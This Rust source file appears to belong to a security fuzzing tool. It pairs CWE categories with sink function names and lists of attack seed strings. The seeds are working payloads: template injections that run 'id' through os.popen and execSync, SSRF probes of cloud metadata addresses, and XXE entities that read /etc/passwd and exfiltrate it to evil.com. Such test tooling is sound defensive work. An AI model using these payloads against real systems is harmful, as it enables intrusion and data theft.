use super::{CweCategory, CweEntry};
use crate::seeds::SeedValue;

pub fn entries() -> Vec<CweEntry> {
    vec![
        CweEntry {
            id: 134,
            name: "Use of Externally-Controlled Format String",
            category: CweCategory::Injection,
            sinks: &[
                "format", "printf", "sprintf", "fprintf", "snprintf",
                "format_args", "write!", "writeln!", "print!", "println!",
                "String.format", "f\"", "format_string",
            ],
            attack_inputs: format_attacks,
        },
        CweEntry {
            id: 90,
            name: "LDAP Injection",
            category: CweCategory::Injection,
            sinks: &[
                "ldap_search", "ldap_bind", "ldap_modify",
                "search", "bind", "modify_s",
            ],
            attack_inputs: ldap_attacks,
        },
        CweEntry {
            id: 943,
            name: "NoSQL Injection",
            category: CweCategory::Injection,
            sinks: &[
                "find", "find_one", "aggregate", "update_one",
                "delete_one", "insert_one", "collection",
                "mongo", "redis", "eval",
            ],
            attack_inputs: nosql_attacks,
        },
        CweEntry {
            id: 94,
            name: "Code Injection / Template Injection",
            category: CweCategory::Injection,
            sinks: &[
                "eval", "exec", "compile", "render_template",
                "render", "template", "Jinja2", "Handlebars",
                "ejs", "nunjucks", "pug",
            ],
            attack_inputs: template_attacks,
        },
        CweEntry {
            id: 918,
            name: "Server-Side Request Forgery (SSRF)",
            category: CweCategory::Injection,
            sinks: &[
                "fetch", "request", "get", "post", "urlopen",
                "http_get", "http_post", "HttpClient",
                "reqwest", "urllib", "requests",
            ],
            attack_inputs: ssrf_attacks,
        },
        CweEntry {
            id: 611,
            name: "XXE (XML External Entity)",
            category: CweCategory::Deserialization,
            sinks: &[
                "parse_xml", "etree", "SAXParser", "XMLParser",
                "DocumentBuilder", "parseString", "fromstring",
                "xml_parse", "DOMParser",
            ],
            attack_inputs: xxe_attacks,
        },
    ]
}

fn format_attacks() -> Vec<SeedValue> {
    vec![
        SeedValue::String("%s%s%s%s%s%s%s%s%s%s".into()),
        SeedValue::String("%n%n%n%n".into()),
        SeedValue::String("%x%x%x%x".into()),
        SeedValue::String("%10000000s".into()),
        SeedValue::String("%1$s %2$s %3$s".into()),
        SeedValue::String("${userInput}".into()),
        SeedValue::String("{{7*7}}".into()),
        SeedValue::String("{{config}}".into()),
        SeedValue::String("%(name)s".into()),
        SeedValue::String("{{ ''.__class__.__mro__[2].__subclasses__() }}".into()),
    ]
}

fn ldap_attacks() -> Vec<SeedValue> {
    vec![
        SeedValue::String("*".into()),
        SeedValue::String(")(uid=*))(|(uid=*".into()),
        SeedValue::String("admin)(&)".into()),
        SeedValue::String("*)(uid=*))(|(uid=*".into()),
        SeedValue::String(")(|(password=*".into()),
        SeedValue::String("\\2a".into()),
        SeedValue::String("\\28\\29".into()),
        SeedValue::String("cn=*".into()),
        SeedValue::String("|(objectclass=*)".into()),
        SeedValue::String(")(&".into()),
    ]
}

fn nosql_attacks() -> Vec<SeedValue> {
    vec![
        SeedValue::String("{\"$gt\": \"\"}".into()),
        SeedValue::String("{\"$ne\": null}".into()),
        SeedValue::String("{\"$regex\": \".*\"}".into()),
        SeedValue::String("{\"$where\": \"this.password == 'admin'\"}".into()),
        SeedValue::String("'; return true; var x='".into()),
        SeedValue::String("{\"$gt\": 0}".into()),
        SeedValue::String("{\"$exists\": true}".into()),
        SeedValue::String("{\"$nin\": []}".into()),
        SeedValue::String("{\"$or\": [{\"a\":1},{\"a\":2}]}".into()),
        SeedValue::String("{\"__proto__\": {\"isAdmin\": true}}".into()),
    ]
}

fn template_attacks() -> Vec<SeedValue> {
    vec![
        SeedValue::String("{{7*7}}".into()),
        SeedValue::String("{{config}}".into()),
        SeedValue::String("{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}".into()),
        SeedValue::String("${7*7}".into()),
        SeedValue::String("<%= 7*7 %>".into()),
        SeedValue::String("#{7*7}".into()),
        SeedValue::String("{{ ''.__class__.__mro__[2].__subclasses__() }}".into()),
        SeedValue::String("{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}".into()),
        SeedValue::String("{{constructor.constructor('return process.env')()}}".into()),
        SeedValue::String("{{this.constructor.constructor('return process.mainModule.require(\"child_process\").execSync(\"id\")')()}}".into()),
    ]
}

fn ssrf_attacks() -> Vec<SeedValue> {
    vec![
        SeedValue::String("http://127.0.0.1:22".into()),
        SeedValue::String("http://localhost/admin".into()),
        SeedValue::String("http://169.254.169.254/latest/meta-data/".into()),
        SeedValue::String("http://[::1]/".into()),
        SeedValue::String("file:///etc/passwd".into()),
        SeedValue::String("gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0aINFO%0d%0a".into()),
        SeedValue::String("http://0.0.0.0/".into()),
        SeedValue::String("http://metadata.google.internal/".into()),
        SeedValue::String("dict://127.0.0.1:11211/stat".into()),
        SeedValue::String("http://[::ffff:127.0.0.1]/".into()),
    ]
}

fn xxe_attacks() -> Vec<SeedValue> {
    vec![
        SeedValue::String(r#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>"#.into()),
        SeedValue::String(r#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>"#.into()),
        SeedValue::String(r#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]>"#.into()),
        SeedValue::String(r#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://evil.com/evil.dtd">%xxe;%send;]>"#.into()),
        SeedValue::String(r#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>"#.into()),
        SeedValue::String(r#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><foo>&xxe;</foo>"#.into()),
        SeedValue::String(r#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "data://text/plain;base64,SGVsbG8gV29ybGQ=">]><foo>&xxe;</foo>"#.into()),
        SeedValue::String(r#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://evil.com/?x=%file;'>">%eval;%exfil;]>"#.into()),
        SeedValue::String(r#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>"#.into()),
        SeedValue::String(r#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "jar:http://evil.com/evil.jar!/">]><foo>&xxe;</foo>"#.into()),
    ]
}
